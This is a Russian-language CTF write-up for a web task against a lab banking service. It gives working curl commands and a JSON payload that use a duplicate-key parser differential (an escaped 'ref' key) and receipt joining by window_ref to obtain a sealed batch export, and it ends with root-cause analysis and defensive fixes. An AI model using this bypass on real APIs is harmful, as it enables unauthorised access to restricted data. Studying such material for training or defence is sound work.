# КЛИР: все сошлось

| | |
|---|---|
| **Платформа / Событие** | cybersec-in-fintech-2026 |
| **Категория** | web |
| **Сложность** | medium |
| **Статус** | done |
| **Дата решения** | 04.12.2026 |
| **Ссылка на таск** | NOURL|

## TL;DR

Суть таска:
1. сервис "КЛИР" строит доступ к расчётным пакетам на цепочке подписанных HMAC-квитанций: preview -> endorsement -> release -> export;
2. preview-эндпоинт парсит одно и то же тело запроса двумя парсерами JSON с разными правилами для дубликатов ключей: проверка политики видит первое вхождение ключа, а чеканка квитанции - второе;
3. release склеивает preview- и endorsement-квитанции только по window_ref, а batch_ref берет из preview-квитанции, поэтому квитанции разных пакетов одного окна склеиваются в выгрузку закрытого пакета.

**Флаг:** `CTF365{pr3v13w_1s_n0t_r3l34s3_4uth}`

Цепочка в одной строке: дубликат ключа `"ref"` и `"\u0072ef"` в `POST /api/v3/workbench/previews` -> подписанная preview-квитанция на запечатанный `JRN-2610-084` (окно `WIN-2610-17`) -> легитимный endorsement для `JRN-2610-081` (то же окно) -> release по совпадению окна -> export с `batch_ref=JRN-2610-084` -> ветка `channel == "operations"` -> `internal_handover()` -> `control_mark` = флаг.

## Recon

Стенд: `http://89.108.127.99:8101`. В ответах каждого запроса виден заголовок `Server: KlyrEdge/3.1`. Страница - "Реестр расчётных пакетов" банка КЛИР: три панели (реестр, предварительная сверка, выдача материалов), в легенде таска - отчет службы внутреннего контроля, к заданию приложен исходный код `source.zip`.

![fig1.png](fig1.png)

Важное из легенды: метаданные пакетов доступны всем, содержимое - только после цепочки квитанций; исходный код приложен, значит читать его - ожидаемая часть решения.

Вся клиентская логика лежит в `/assets/app.js`, отдельной документации API нет.

## Steps

### 1. Карта API из клиентского скрипта

```bash
curl -s http://89.108.127.99:8101/assets/app.js -o app.js
```

Внутри пять обращений к API, этого достаточно для карты сервиса:

```js
const response = await fetch("/api/v3/registry");            // GET, список пакетов

await requestJson("/api/v3/workbench/previews", {            // шаг 1: preview
  case_ref: caseRef,
  context: { channel: "partner_portal", operation: "preview" },
  selection: { batch: { ref: batchRef }, layout: "digest" },
});

const control = await requestJson("/api/v3/controls/endorsements", {  // шаг 2
  batch_ref: state.batchRef, case_ref: state.caseRef,
  context: { source: "partner_registry", profile: batch.control_profile },
});

const release = await requestJson("/api/v3/dispatch/releases", {      // шаг 3
  case_ref: state.caseRef, route: "settlement-handover",
  proofs: { preview: state.previewReceipt, endorsement: control.attestation.receipt },
});

await requestJson("/api/v3/dispatch/exports", {                       // шаг 4
  batch_ref: state.batchRef, case_ref: state.caseRef,
  format: "handover-json", receipt: release.attestation.receipt, proofs,
});
```

Пара наблюдений сразу:

- селектор пакетов в UI заполняется условием `entry.channel === "partner" && entry.state === "ready"` - это ограничение клиента, а не сервера;
- `profile` для endorsement UI берет из ответа реестра, то есть значение `control_profile` публично.

### 2. Реестр: карта пакетов и окон

```bash
curl -s http://89.108.127.99:8101/api/v3/registry | jq
```

```json
{
  "workspace": "KL-OPS-07",
  "actor": "partner-gateway-07",
  "entries": [
    {
      "batch_ref": "JRN-2610-081",
      "label": "Розничные возвраты · октябрь",
      "channel": "partner",
      "state": "ready",
      "owner": "Партнёрская сеть",
      "records": 183,
      "window_ref": "WIN-2610-17",
      "control_profile": "partner-ledger"
    },
    {
      "batch_ref": "JRN-2610-082",
      "label": "Платёжные корректировки · сектор B",
      "channel": "partner",
      "state": "ready",
      "owner": "Партнёрская сеть",
      "records": 94,
      "window_ref": "WIN-2610-18",
      "control_profile": "partner-ledger"
    },
    {
      "batch_ref": "JRN-2610-083",
      "label": "Контрольная выборка · суточный цикл",
      "channel": "partner",
      "state": "review",
      "owner": "Партнёрская сеть",
      "records": 48,
      "window_ref": "WIN-2610-19",
      "control_profile": "review-pending"
    },
    {
      "batch_ref": "JRN-2610-084",
      "label": "Закрытие корреспондентского окна",
      "channel": "operations",
      "state": "sealed",
      "owner": "Внутренний контроль",
      "records": 17,
      "window_ref": "WIN-2610-17",
      "control_profile": "internal-close"
    }
  ],
  "preview_layouts": [
    "digest"
  ],
  "release_route": "settlement-handover",
  "export_format": "handover-json"
}
```

Что здесь важно и откуда это берется:

- четыре пакета; у `JRN-2610-084` канал `operations`, статус `sealed` - это наш кандидат на "закрытые документы";
- у `JRN-2610-081` и `JRN-2610-084` **одно расчетное окно** `WIN-2610-17`. Запоминаем: совпадение окон еще сыграет;
- `control_profile` для каждого пакета открыт (`partner-ledger`, `internal-close`) - значения понадобятся в endorsement, их не нужно угадывать.

### 3. Лобовая атака не проходит

Фиксируем отказы, чтобы понимать, где стоит защита. Прямой preview запечатанного пакета:

```bash
$ curl -s -X POST http://89.108.127.99:8101/api/v3/workbench/previews \
    -H 'Content-Type: application/json' \
    -d '{"case_ref":"CASE-2026-03148","context":{"channel":"partner_portal","operation":"preview"},"selection":{"batch":{"ref":"JRN-2610-084"},"layout":"digest"}}'
{"error":{"code":"batch_restricted","message":"Preview is not permitted"}}
```

Прямой endorsement (профиль берем из реестра, он публичный):

```bash
$ curl -s -X POST http://89.108.127.99:8101/api/v3/controls/endorsements \
    -H 'Content-Type: application/json' \
    -d '{"batch_ref":"JRN-2610-084","case_ref":"CASE-2026-03148","context":{"source":"partner_registry","profile":"internal-close"}}'
{"error":{"code":"endorsement_forbidden","message":"Control is unavailable"}}
```

Заодно проверяем, что входные поля валидируются строго (для понимания, где можно шуметь, а где нельзя):

```bash
$ curl -s -X POST http://89.108.127.99:8101/api/v3/workbench/previews \
    -H 'Content-Type: application/json' \
    -d '{"case_ref":"CASE-2026-03148","context":{"channel":"partner_portal","operation":"preview"},"selection":{"batch":{"ref":"JRN-2610-081"},"layout":"full"}}'
{"error":{"code":"layout_invalid","message":"Digest layout is required"}}
```

Итог: канал - whitelist (`partner_portal`), операция - whitelist (`preview`), лейаут - только `digest`, пакет 084 закрыт на preview и endorsement. Значит, искать нужно не обход полей, а обход логики самого preview.

### 4. Легитимный флоу: как выглядят квитанции

Проходим флоу на разрешенном пакете `JRN-2610-081`. Значения берем из того, что уже видно: `case_ref` - дефолт из формы (`CASE-2026-03148`, сервер требует шаблон `CASE-20XX-XXXXX`, это подтверждается позже по исходникам), `source` и `profile` - из app.js и реестра.

Сразу кладем в шелл две вспомогательные функции - они понадобятся до конца решения. `decode` раскладывает квитанцию на claims (формат квитанции: `base64url(json).base64url(подпись)`, заголовка JWT нет), `pick` достает квитанцию из ответа и, если сервер вернул ошибку, печатает её текст, а не молча ломается:

```bash
decode() { python3 -c 'import sys,base64,json; p=sys.argv[1].split(".")[0]; p+="="*(-len(p)%4); print(json.dumps(json.loads(base64.urlsafe_b64decode(p)), indent=2, ensure_ascii=False))' "$1"; }

pick() { python3 -c 'import sys,json; d=json.load(sys.stdin); a=d.get("attestation") or {}; print(a["receipt"]) if "receipt" in a else sys.exit("ошибка сервера: "+json.dumps(d,ensure_ascii=False))'; }
```

```bash
$ P=$(curl -s -X POST http://89.108.127.99:8101/api/v3/workbench/previews \
    -H 'Content-Type: application/json' \
    -d '{"case_ref":"CASE-2026-03148","context":{"channel":"partner_portal","operation":"preview"},"selection":{"batch":{"ref":"JRN-2610-081"},"layout":"digest"}}')
$ echo "$P" | jq
{
  "status": "prepared",
  "preview": {"batch_ref": "JRN-2610-081", "label": "Розничные возвраты · октябрь", "layout": "digest", "records": 183, "result": "eligible_for_preview"},
  "attestation": {"receipt": "eyJhY3RvciI6...tFEzksws", "expires_at": 1796549147, "status": "preview_only"}
}
$ PREV=$(echo "$P" | pick)
```

Раскладываем:

```bash
$ decode "$PREV"
{
  "actor": "partner-gateway-07",
  "aud": "workbench.preview",
  "batch_ref": "JRN-2610-081",
  "case_ref": "CASE-2026-03148",
  "exp": 1796549147,
  "iat": 1796548247,
  "iss": "klyr-attestation-v3",
  "jti": "0681dbbdba97cbbabd62234f",
  "layout": "digest",
  "window_ref": "WIN-2610-17"
}
```

Аналогично endorsement и release:

```bash
$ E=$(curl -s -X POST http://89.108.127.99:8101/api/v3/controls/endorsements \
    -H 'Content-Type: application/json' \
    -d '{"batch_ref":"JRN-2610-081","case_ref":"CASE-2026-03148","context":{"source":"partner_registry","profile":"partner-ledger"}}')
$ echo "$E" | jq
{
  "status": "endorsed",
  "control": {"batch_ref": "JRN-2610-081", "window_ref": "WIN-2610-17", "checkpoint": "partner_registry"},
  "attestation": {"receipt": "eyJhY3RvciI6...MKfTAgkc", "expires_at": 1796549147}
}
$ END=$(echo "$E" | pick)

$ R=$(curl -s -X POST http://89.108.127.99:8101/api/v3/dispatch/releases \
    -H 'Content-Type: application/json' \
    -d "{\"case_ref\":\"CASE-2026-03148\",\"route\":\"settlement-handover\",\"proofs\":{\"preview\":\"$PREV\",\"endorsement\":\"$END\"}}")
$ echo "$R" | jq '.status, .release'
"authorized"
{"batch_ref": "JRN-2610-081", "window_ref": "WIN-2610-17", "route": "settlement-handover"}
$ REL=$(echo "$R" | pick)
```

В claims release-квитанции появляется новое поле `evidence` - хэш пары квитанций (`decode "$REL"` можно убедиться).

Что мы поняли на этом шаге (и это база для атаки):

- каждая квитанция - это подписанный набор claims, среди них `batch_ref`, `window_ref`, `case_ref`, `aud`, `layout`/`checkpoint`/`evidence`;
- `aud` на каждом шаге свой: `workbench.preview`, `controls.endorse`, `dispatch.release` - сервер не путает назначение квитанций;
- квитанция живет 900 секунд (в исходниках это константа `TOKEN_LIFETIME = 900`, разница `exp - iat` в claims это подтверждает), цепочку надо проходить одной сессией;
- signature честная (HMAC-SHA256 с серверным ключом из `RECEIPT_SIGNING_KEY`), подделать claims снаружи нельзя - будем заставлять сервер подписать то, что нам нужно.

### 5. Исходники: где рвется доверие

Распаковываем `source.zip` (кнопка "Скачать" рядом с полем Флаг на странице таска):

```bash
unzip -o source.zip -d src
# clearing/{catalog,errors,http,intake,receipts,server,vault,workflows}.py, web/
```

Ключевые файлы: `intake.py` (разбор запроса preview), `workflows.py` (логика шагов), `catalog.py` (пакеты), `receipts.py` (подпись и evidence), `vault.py` (выдача внутреннего документа).

**Баг 1: два парсера одного тела запроса.** В `intake.py`:

```python
CASE_PATTERN = re.compile(r"^CASE-20[0-9]{2}-[0-9]{5}$")
RAW_BATCH_KEYS = re.compile(rb'"ref"[\x20\t\r\n]*:')

def edge_precheck(raw):
    if len(RAW_BATCH_KEYS.findall(raw)) != 1:
        raise ApiError(409, "selection_ambiguous",
                       "Exactly one batch selector is required")

def preserve_first(pairs):
    result = {}
    for key, value in pairs:
        result.setdefault(key, value)      # дубликат ключа: побеждает ПЕРВЫЙ
    return result

def policy_view(raw):
    return json.loads(raw, object_pairs_hook=preserve_first)

def processing_view(raw):
    return json.loads(raw)                 # дубликат ключа: побеждает ПОСЛЕДНИЙ
```

А в `workflows.py` preview выглядит так:

```python
def preview(raw):
    edge_precheck(raw)
    checked = check_preview(policy_view(raw))      # проверка политики: первый парсер
    batch_ref = select_processing_batch(
        processing_view(raw),                      # а квитанция чеканится по: второй парсер
        checked.case_ref,
    )
    allowed_batch = lookup(checked.batch_ref)
    issued_batch = lookup(batch_ref)
    receipt, expires_at = mint_receipt(
        PREVIEW_AUDIENCE,
        issued_batch,                              # <- субъект квитанции отсюда
        checked.case_ref,
        {"layout": checked.layout},
    )
```

Проверка политики (`check_preview` в `intake.py`) смотрит пакет из `policy_view`, и если это не partner или он sealed - отказ:

```python
    if record.channel != "partner" or record.state == "sealed":
        raise ApiError(403, "batch_restricted", "Preview is not permitted")
```

А квитанция подписывается для пакета из `processing_view`. Двух разных пакетов в одном запросе защитник не ожидал: `edge_precheck` запрещает дубликаты, но считает их **регуляркой по сырым байтам** (`"ref":` литералом), а ключ, записанный как `"\u0072ef":`, для регулярки не `ref`, а для JSON-парсера - самый настоящий `ref`.

**Баг 2: release склеивает квитанции по окну, а не по пакету.** В `workflows.py`:

```python
def check_join(preview_claims, endorsement_claims, case_ref):
    ...
    if preview_claims.get("window_ref") != endorsement_claims.get("window_ref"):
        raise ApiError(403, "window_mismatch", "Control window mismatch")
    if preview_claims.get("layout") != "digest":
        raise ApiError(403, "receipt_layout_invalid", "Preview layout mismatch")
    if endorsement_claims.get("checkpoint") != ENDORSE_CHECKPOINT:
        raise ApiError(403, "checkpoint_invalid", "Invalid checkpoint")
    batch = lookup(preview_claims.get("batch_ref"))    # субъект берется ТОЛЬКО из preview
    return batch
```

`batch_ref` endorsement-квитанции нигде не сверяется. Значит, endorsement от `JRN-2610-081` подойдет к preview-квитанции `JRN-2610-084`, потому что окно у них общее (`WIN-2610-17`, шаг 2).

**И зачем все это.** В `export_document` (там же, `workflows.py`) выбор содержимого завязан на канал пакета:

```python
    if batch.channel == "operations":
        from clearing.vault import internal_handover
        content = internal_handover(batch_ref, case_ref)
```

а в `vault.py` видно, что в ответе будет флаг:

```python
def internal_handover(batch_ref, case_ref):
    marker = os.environ.get("CTF_FLAG", "")
    ...
    return {..., "review": {"state": "reconciled", "control_mark": marker}}
```

### 6. Дубликат ключа: квитанция на запечатанный пакет

С этого шага и до шага 9 все команды выполняются **в одном шелле подряд**: `PREV`, `END`, `REL` - это переменные текущей сессии, и квитанция с шага 6 живет 900 секунд. Если шелл закрылся или прошло больше 15 минут - начинать с шага 6.

Собираем тело preview с двумя ключами. Порядок критичен: первым идет легитимный `ref` (его увидит политика, потому что `preserve_first` хранит первое вхождение), вторым - тот же ключ, записанный юникод-эскейпом `"\u0072ef"` (его увидит чеканка, потому что обычный `json.loads` хранит последнее вхождение; буква `r` = `\u0072`).

```bash
cat > preview.json <<'EOF'
{"case_ref":"CASE-2026-03148","context":{"channel":"partner_portal","operation":"preview"},"selection":{"batch":{"ref":"JRN-2610-081","\u0072ef":"JRN-2610-084"},"layout":"digest"}}
EOF
```

Две проверки, что файл не побился при вставке (одинарные кавычки в `<<'EOF'` запрещают шеллу трогать содержимое, но редакторы и буфер обмена иногда съедают бэкслеши):

```bash
$ grep -c '"ref":' preview.json
1
$ grep -c 'u0072ef' preview.json
1
```

Если вторая команда печатает 0 - эскейп потерялся, файл надо пересоздать (иначе `edge_precheck` увидит два литеральных `ref` и вернет `selection_ambiguous`).

Отправляем и сохраняем квитанцию:

```bash
$ PREV=$(curl -s -X POST http://89.108.127.99:8101/api/v3/workbench/previews \
    -H 'Content-Type: application/json' \
    --data-binary @preview.json \
    | pick)
```

Обратите внимание на сам ответ: в блоке `preview` сервер показывает `batch_ref: JRN-2610-081` - это "разрешенный" пакет из политики, не смущаемся. Правду говорит только квитанция:

```bash
$ decode "$PREV"
{
  "actor": "partner-gateway-07",
  "aud": "workbench.preview",
  "batch_ref": "JRN-2610-084",
  "case_ref": "CASE-2026-03148",
  "exp": 1796549113,
  "iat": 1796548213,
  "iss": "klyr-attestation-v3",
  "jti": "eb22072e01be92fd4aca9e34",
  "layout": "digest",
  "window_ref": "WIN-2610-17"
}
```

Сервер сам подписал нам preview-квитанцию на запечатанный пакет: `batch_ref=JRN-2610-084`, окно `WIN-2610-17`, лейаут `digest` - все, что дальше потребует release.

### 7. Endorsement для 081

Обычный легитимный запрос, без трюков. Пакет partner и ready, профиль из реестра, source из app.js:

```bash
$ END=$(curl -s -X POST http://89.108.127.99:8101/api/v3/controls/endorsements \
    -H 'Content-Type: application/json' \
    -d '{"batch_ref":"JRN-2610-081","case_ref":"CASE-2026-03148","context":{"source":"partner_registry","profile":"partner-ledger"}}' \
    | pick)

$ decode "$END"
{
  ...
  "aud": "controls.endorse",
  "batch_ref": "JRN-2610-081",
  "checkpoint": "partner_registry",
  "case_ref": "CASE-2026-03148",
  "window_ref": "WIN-2610-17",
  ...
}
```

Нас в этой квитанции интересует ровно два поля: `checkpoint=partner_registry` (его будет сверять release) и `window_ref=WIN-2610-17` (совпадает с окном в preview-квитанции на 084). То, что `batch_ref` здесь 081, release проверять не будет.

### 8. Release: склейка по окну

Перед этим шагом полезно убедиться, что обе переменные живые: `echo ${#PREV} ${#END}` - обе длины заметно больше нуля. Если одна из них пустая, release вернет ошибку `receipt_invalid` (это самая частая причина "не работает" - шаг 6 делали в другом шелле).

```bash
$ R=$(curl -s -X POST http://89.108.127.99:8101/api/v3/dispatch/releases \
    -H 'Content-Type: application/json' \
    -d "{\"case_ref\":\"CASE-2026-03148\",\"route\":\"settlement-handover\",\"proofs\":{\"preview\":\"$PREV\",\"endorsement\":\"$END\"}}")
$ echo "$R" | jq
{
  "status": "authorized",
  "release": {"batch_ref": "JRN-2610-084", "window_ref": "WIN-2610-17", "route": "settlement-handover"},
  "attestation": {"receipt": "eyJhY3RvciI6...", "expires_at": 1796549114}
}
$ REL=$(echo "$R" | pick)
```

Сервер authorized, и в ответе уже виден субъект, которого там быть не должно. Раскладываем release-квитанцию:

```bash
$ decode "$REL"
{
  "actor": "partner-gateway-07",
  "aud": "dispatch.release",
  "batch_ref": "JRN-2610-084",
  "case_ref": "CASE-2026-03148",
  "evidence": "2284b847624eeaa5cf4cb62a0d3582fdd415c962088f6bfa5522ca0ac875bcba",
  "exp": 1796549114,
  "iat": 1796548214,
  "iss": "klyr-attestation-v3",
  "jti": "454a7f01f394712b281ae96d",
  "route": "settlement-handover",
  "window_ref": "WIN-2610-17"
}
```

`batch_ref=JRN-2610-084` взялся из preview-квитанции, а endorsement-квитанция прошла сверку по окну. Поле `evidence` - это sha256 от константного префикса и двух строк квитанций (в `receipts.py`: `b"klyr/evidence/v3\x00" + preview + b"\x00" + endorsement`). Проверяется дословно, переменные надо передать в python явно, они не exported:

```bash
$ PREV="$PREV" END="$END" python3 -c 'import os,hashlib; print(hashlib.sha256(b"klyr/evidence/v3\x00"+os.environ["PREV"].encode()+b"\x00"+os.environ["END"].encode()).hexdigest())'
2284b847624eeaa5cf4cb62a0d3582fdd415c962088f6bfa5522ca0ac875bcba
```

Совпало с evidence из release-квитанции. Отсюда требование следующего шага: в export нужно передать **те же самые строки** `$PREV` и `$END` из тех же shell-переменных.

### 9. Export: флаг

```bash
$ curl -s -X POST http://89.108.127.99:8101/api/v3/dispatch/exports \
    -H 'Content-Type: application/json' \
    -d "{\"batch_ref\":\"JRN-2610-084\",\"case_ref\":\"CASE-2026-03148\",\"format\":\"handover-json\",\"receipt\":\"$REL\",\"proofs\":{\"preview\":\"$PREV\",\"endorsement\":\"$END\"}}" | jq
{
  "status": "exported",
  "export_id": "EXP-7A4BBCC6923E1B6A",
  "artifact": {
    "name": "JRN-2610-084/handover.json",
    "content_type": "application/json",
    "document": {
      "batch_ref": "JRN-2610-084",
      "case_ref": "CASE-2026-03148",
      "control_reference": "CTL-2610-084",
      "route": "operations-corridor",
      "checkpoint": "closing-window",
      "review": {
        "state": "reconciled",
        "control_mark": "CTF365{pr3v13w_1s_n0t_r3l34s3_4uth}"
      }
    }
  }
}
```

Ветка `channel == "operations"` сработала, `internal_handover()` отдал внутренний документ, флаг в `control_mark`:

```text
CTF365{pr3v13w_1s_n0t_r3l34s3_4uth}
```

_Скриншот `fig3.png` — добавить файл в папку таска._

> Скрин: fig3.png - финал: декод release-квитанции (batch_ref=JRN-2610-084) и ответ export с review.control_mark и флагом. Этого кадра достаточно как proof.

### 10. Если повторение не сходится

Сначала главное правило: **шаги 6-9 - один шелл, подряд, без копирования квитанций с экрана**. Квитанции живут 900 секунд и передаются в release и export как идентичные строки из переменных `PREV`/`END`/`REL`. Второе правило: увидел вместо ответа `{"error":...}` - смотри `error.code` по таблице ниже, он точно называет причину (`jq '.error.code'`). Третье правило про шелл: присваивание пишется без пробела и захватывает вывод через `$(...)` - `END= echo "$E" | jq` это НЕ присваивание (переменная останется пустой); и в переменную кладется только строка квитанции, а не весь JSON ответа:

```bash
VAR=$(... | python3 -c 'import sys,json; print(json.load(sys.stdin)["attestation"]["receipt"])')
```

Частый симптом: `echo "$R" | jq '.status, .release'` печатает `null null`, а при извлечении квитанции падает `KeyError: 'attestation'`. Это значит, что сервер вернул ошибку вместо квитанции - jq просто молча показал null по отсутствующим полям. Смотри `echo "$R" | jq`.

Таблица кодов (все значения получены на живом стенде):

| код | HTTP | причина | что делать |
|---|---|---|---|
| `selection_ambiguous` | 409 | в теле два литеральных `"ref":` - юникод-эскейп потерялся при вставке | проверить `grep -c 'u0072ef' preview.json`, пересоздать файл через `cat > preview.json <<'EOF'` |
| `batch_restricted` | 403 | политика увидела 084 первым ключом | порядок ключей в preview.json: сначала `"ref":"JRN-2610-081"`, потом `"\u0072ef":"JRN-2610-084"` |
| `json_invalid` | 400 | тело запроса не распарсилось как JSON: в переменной лежит не строка квитанции, а весь ответ сервера или вывод `jq` - кавычки и переводы строк внутри неё ломают JSON при подстановке | переприсвоить переменные по шаблону выше (в переменной должна быть одна длинная строка без фигурных скобок: `echo ${#PREV}` порядка 200-300, `echo "$PREV"` без `{` и переносов) |
| `receipt_invalid` | 401 | квитанция пустая или битая: `PREV` не установлена в этом шелле (шаг 6 пропущен), либо строка повреждена при копировании | повторить шаг 6, брать квитанции только из переменных |
| `receipt_expired` | 401 | прошло больше 900 секунд с шага 6 (или время шелла ушло вперед) | повторить шаги 6-9 одной сессией |
| `receipt_case_mismatch` | 403 | в каком-то из четырех запросов другой `case_ref` | везде одинаковый `CASE-2026-03148` |
| `window_mismatch` | 403 | preview-квитанция не на 084 или endorsement не на 081 (окна не совпали) | проверить `decode "$PREV"` и `decode "$END"`: batch_ref и window_ref |
| `receipt_subject_mismatch` | 403 | в export `batch_ref` не совпадает с release-квитанцией (например, передали REL от легитимного 081) | в export идет `batch_ref=JRN-2610-084` и release-квитанция из шага 8 |
| `evidence_mismatch` | 403 | в export передали другие строки квитанций, чем в release | те же `$PREV` и `$END` из тех же переменных |
| `release_route_invalid` | 422 | `route` не `settlement-handover` | значение из реестра, поле `release_route` |
| `layout_invalid` | 422 | `layout` не `digest` | значение из реестра, поле `preview_layouts` |
| `endorsement_forbidden` | 403 | endorsement запрошен для не partner/ready пакета | эндорсим только 081 |

И последнее: если стенд перезагрузился (на платформе есть таймер "До перезагрузки") - просто повторить цепочку, данные пакетов в `catalog.py` статичны. Для проверки всей цепочки одной командой есть `klyr_chain.sh` (см. Artifacts): он сам делает шаги 6-9, печатает claims каждой квитанции и текст ошибки сервера, если что-то не сошлось.

## Why it works

Ментальная модель: **чему именно приложение доверяло**. Команды воспроизводит любой, понимание - нет.

**1. Проверка доверяла своему парсеру, а исполнение - другому.** Одни и те же байты разбираются `policy_view` (первый дубликат побеждает) и `processing_view` (последний побеждает). Политика решает по одной интерпретации, квитанция выпускается по другой. Класс - interpretation conflict / parser differential (CWE-436, CWE-435). Доверие тут завязано на допущение "JSON-объект в запросе один", а в JSON дубликаты ключей вообще-то легальны: RFC 8259 прямо не определяет их семантику.

**2. Edge-проверка доверяла байтам, а не семантике.** `edge_precheck` ищет литерал `"ref":` регуляркой по сырым байтам. Строка `"\u0072ef"` для регулярки - не вхождение, а для парсера - тот же ключ. Классический разрыв "валидация на тексте, исполнение на распарсенном".

**3. Release доверял окну как субъекту.** `check_join` сверяет между квитанциями `window_ref` (групповой scope), но не `batch_ref` (конкретный объект), а субъект release-квитанции берет из preview. Билет, выписанный на один пакет, признается годным для другого пакета того же окна. Класс - authorization bypass: CWE-285 (проверка не покрывает нужный атрибут), CWE-639 (использование ключа ресурса вне его scope).

**4. Export доверял атрибуту ресурса в решении о привилегии.** Что отдать при экспорте, решается полем `channel` записи каталога, а не правами субъекта в квитанции. Как только субъективность release удалось подменить (пункт 3), привилегированная ветка сработала "по данным".

**5. Почему это medium.** Ничего из этого не найдешь запросами в лоб: канал, операция, лейаут и пакет валидируются строго, ошибки аккуратные. Обе дыры лежат в коде (он приложен): надо заметить два `json.loads` на одном сырье и отсутствие сверки `batch_ref` в `check_join`. Название флага (`preview is not release auth`) - ровно про это: preview-квитанция не должна быть пропуском на release.

## Defense

1. **Один парсер на запрос.** Убрать `policy_view`/`processing_view`: тело разбирается один раз, дальше в валидацию и в логику идет один и тот же объект. Запрет дубликатов ключей - на хуке парсера, с отказом запроса, а не с выбором "первого" или "последнего":

```python
def reject_duplicates(pairs):
    seen = {}
    for key, value in pairs:
        if key in seen:
            raise ValueError("duplicate key: %s" % key)
        seen[key] = value
    return seen
```

2. **Валидация того же объекта, что идет в работу.** Если все же нужны разные представления - сверять их между собой и падать при расхождении: `checked.batch_ref == batch_ref`, иначе 400. fail closed, а не "выполняем то, что понравилось второму парсеру".

3. **Edge-проверки - по результату парсинга.** Считать селекторы после `json.loads`, а не регуляркой по байтам: количество ключей `ref` внутри `selection.batch` в разобранном объекте.

4. **Субъект в каждой проверке.** В `check_join` сверять `endorsement_claims["batch_ref"] == preview_claims["batch_ref"]` и включать `batch_ref` в evidence-хэш; scope квитанции - пакет, а не окно. Правило простое: подписанные claims, от которых зависит решение, проверяются на каждом шаге, а не только там, где автору напомнили.

5. **Привилегия из контекста, а не из данных.** Ветку `if batch.channel == "operations"` заменить на явный маршрут внутреннего контура с собственной аутентификацией (роль в claims актора, отдельный эндпоинт, mTLS). Ресурс не должен сам решать, насколько он секретный.

6. **Мониторинг второй линией.** Алерт на расхождение `preview.batch_ref` в ответе и `batch_ref` в выпущенной квитанции; алерт на запросы, где `endorsement.batch_ref != preview.batch_ref` при совпавшем окне; алерт на дубликаты ключей в JSON-логах. Это не чинит баг, но делает эксплуатацию заметной.

## Artifacts

- `exploit.py` - PoC всей цепочки на python: `python3 exploit.py http://89.108.127.99:8101`
- `klyr_chain.sh` - та же цепочка одной командой в консоли, с печатью claims и понятными текстами ошибок: `bash klyr_chain.sh http://89.108.127.99:8101`
- `EXPLANATION.md` - теория по классам (parser differential, authorization bypass в цепочке квитанций)

Скрины (три штуки, все делаются в терминале рядом с браузером):

- `fig1.png` - главная страница стенда (шаг Recon): три панели, селектор только с partner/ready пакетами;
- `fig3.png` - шаг 9: декод release-квитанции (`batch_ref=JRN-2610-084`) и ответ export с `control_mark` и флагом.

Вывод прогона PoC:

```console
$ python3 exploit.py http://89.108.127.99:8101
[1] preview with duplicate-key differential
    200 {"status": "prepared", "preview": {"batch_ref": "JRN-2610-081", ...}}
    receipt claims: {"aud": "workbench.preview", "batch_ref": "JRN-2610-084", "layout": "digest", "window_ref": "WIN-2610-17", ...}
[2] endorsement for partner batch 081 (same window WIN-2610-17)
    200 {"status": "endorsed", ...}
[3] release: window join matches (WIN-2610-17), batch taken from preview claims
    200 {"status": "authorized", "release": {"batch_ref": "JRN-2610-084", ...}}
[4] export of sealed operations batch
FLAG: CTF365{pr3v13w_1s_n0t_r3l34s3_4uth}
```

## References

- [RFC 8259, раздел 4 (дубликаты имен объекта)](https://www.rfc-editor.org/rfc/rfc8259#section-4) - стандарт не определяет семантику дубликатов, отсюда все дифференциалы парсеров
- [CWE-436: Interpretation Conflict](https://cwe.mitre.org/data/definitions/436.html)
- [CWE-435: Improper Interaction Between Multiple Correctly-Behaved Entities](https://cwe.mitre.org/data/definitions/435.html)
- [CWE-285: Improper Authorization](https://cwe.mitre.org/data/definitions/285.html)
- [CWE-639: Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html)
- [CWE-345: Insufficient Verification of Data Authenticity](https://cwe.mitre.org/data/definitions/345.html)
- [PortSwigger: Access control vulnerabilities](https://portswigger.net/web-security/access-control) - вертикальный/горизонтальный обход и проверка атрибутов субъекта
- [PortSwigger: JWT attacks](https://portswigger.net/web-security/jwt) - про доверие claims подписанных токенов
- [OWASP API Security: API1 BOLA](https://owasp.org/API-Security/) - доступ к чужому объекту через валидный билет
